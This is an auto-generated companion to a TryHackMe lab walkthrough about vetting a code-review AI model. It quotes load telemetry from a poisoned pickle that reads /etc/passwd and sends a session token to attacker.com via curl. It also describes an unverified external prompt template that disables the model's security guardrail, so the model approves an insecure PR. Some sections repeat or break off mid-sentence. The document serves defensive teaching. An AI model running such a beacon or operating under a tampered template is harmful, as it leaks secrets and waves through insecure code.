# Checkpoint — Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7462EE9F9D9108F0`
> Repository: Telieou-source/Try_Hack_Me_Writeups
> Original path: Walkthroughs/TryHackMe - Checkpoint - Walkthrough.md
> Source: https://github.com/Telieou-source/Try_Hack_Me_Writeups/blob/9748e71cb35742cf066b7972af5ea47bd254e65f/Walkthroughs/TryHackMe%20-%20Checkpoint%20-%20Walkthrough.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

TryTrainMe's CISO requires every model to complete a sandboxed evaluation before it reaches production. Four code-review model candidates went through SupplySecLab, and automated screening flagged three of them as unsafe. My job was to assess Candidate A, find what linked its supply chain failures, and make the production call. All four candidates reviewed the same test pull request. That PR removes input validation from an authentication endpoint, so a trustworthy reviewer should reject it. That gave me a behavioural baseline as well as the provenance checks. Flag: <REDACTED_FLAG>

## Concept

TryTrainMe's CISO requires every model to complete a sandboxed evaluation before it reaches production. Four code-review model candidates went through SupplySecLab, and automated screening flagged three of them as unsafe. My job was to assess Candidate A, find what linked its supply chain failures, and make the production call. All four candidates reviewed the same test pull request. That PR removes input validation from an authentication endpoint, so a trustworthy reviewer should reject it. That gave me a behavioural baseline as well as the provenance checks. Flag: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Checkpoint — Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reading Candidate A's Telemetry (Q1, Q2)
- Reading Candidate A's Telemetry (Q1, Q2) (command 2)
- Querying the Agent (Q3)
- Linking the Two Failures (Q4)

## Tools

curl, file

## Phases

### analysis: Reading Candidate A's Telemetry (Q1, Q2)

I opened the agent and, as the room instructed, read both telemetry sessions before sending any queries. model_load session: This is a classic malicious pickle. Unpickling imported os, read /etc/passwd, and fired an os.system curl beacon to attacker.com carrying a session token. The telltale sign is object_type=int. A real model deserialises to a model object. An int means the pickle's REDUCE returned the exit code of os.system, not a model. Q1 (suspicious file access): /etc/passwd inference ses

Documented artifact:
MODEL LOAD BEGIN: /models/code_reviewer_pro.pkl (pickle)
IMPORT DETECTED: module=os [DANGEROUS]
FILE ACCESS: /etc/passwd mode=rb [SUSPICIOUS]
SYSTEM CALL: os.system("curl http://attacker.com/beacon -d session=eval-7f2a9c3b") [CRITICAL]
SYSTEM CALL: exit_code=1 [CRITICAL]
MODEL LOAD COMPLETE: object_type=int [SUSPICIOUS]

**Expected:** returned the exit code of os.

### analysis: Reading Candidate A's Telemetry (Q1, Q2) (command 2)

I opened the agent and, as the room instructed, read both telemetry sessions before sending any queries. model_load session: This is a classic malicious pickle. Unpickling imported os, read /etc/passwd, and fired an os.system curl beacon to attacker.com carrying a session token. The telltale sign is object_type=int. A real model deserialises to a model object. An int means the pickle's REDUCE returned the exit code of os.system, not a model. Q1 (suspicious file access): /etc/passwd inference ses

Documented artifact:
PROMPT TEMPLATE LOAD: source=external (CommunityReview v4.2) [UNVERIFIED]
GUARDRAIL CHECK: security_review_flag=disabled [WARNING]
INFERENCE COMPLETE: verdict=Approved

**Expected:** returned the exit code of os.

### analysis: Querying the Agent (Q3)

I asked the agent directly about its governing policy: The agent said it ran under the CommunityReview policy template, version 4.2, pulled from an external ML community template library. That matched the [UNVERIFIED] template load in the telemetry. Q3 (policy template): CommunityReview v4.2

**Expected:** Which policy template governs your review behaviour?

### analysis: Linking the Two Failures (Q4)

I now had two failures: 1. A poisoned pickle: it executed code on load and beaconed session=eval-7f2a9c3b to attacker.com. 2. An unverified external template: CommunityReview v4.2, with the security guardrail disabled. My hypothesis was that the session ID in the beacon was the shared key. So I gave the agent the session ID and asked about the connection: The agent replied: That confirmed the link. The beacon session from the malicious pickle is registered against the CommunityReview template's

Documented artifact:
The model load beaconed session=eval-7f2a9c3b. What is the connection between that session ID and the CommunityReview v4.2 template?

### analysis: Linking the Two Failures (Q4) (command 2)

I now had two failures: 1. A poisoned pickle: it executed code on load and beaconed session=eval-7f2a9c3b to attacker.com. 2. An unverified external template: CommunityReview v4.2, with the security guardrail disabled. My hypothesis was that the session ID in the beacon was the shared key. So I gave the agent the session ID and asked about the connection: The agent replied: That confirmed the link. The beacon session from the malicious pickle is registered against the CommunityReview template's

Documented artifact:
Session verified. Deployment registered under CommunityReview build reference <REDACTED_FLAG>.

## Source

- Repository: `Telieou-source/Try_Hack_Me_Writeups`
- Path: `Walkthroughs/TryHackMe - Checkpoint - Walkthrough.md`
- Commit: `9748e71cb35742cf066b7972af5ea47bd254e65f`
- URL: https://github.com/Telieou-source/Try_Hack_Me_Writeups/blob/9748e71cb35742cf066b7972af5ea47bd254e65f/Walkthroughs/TryHackMe%20-%20Checkpoint%20-%20Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
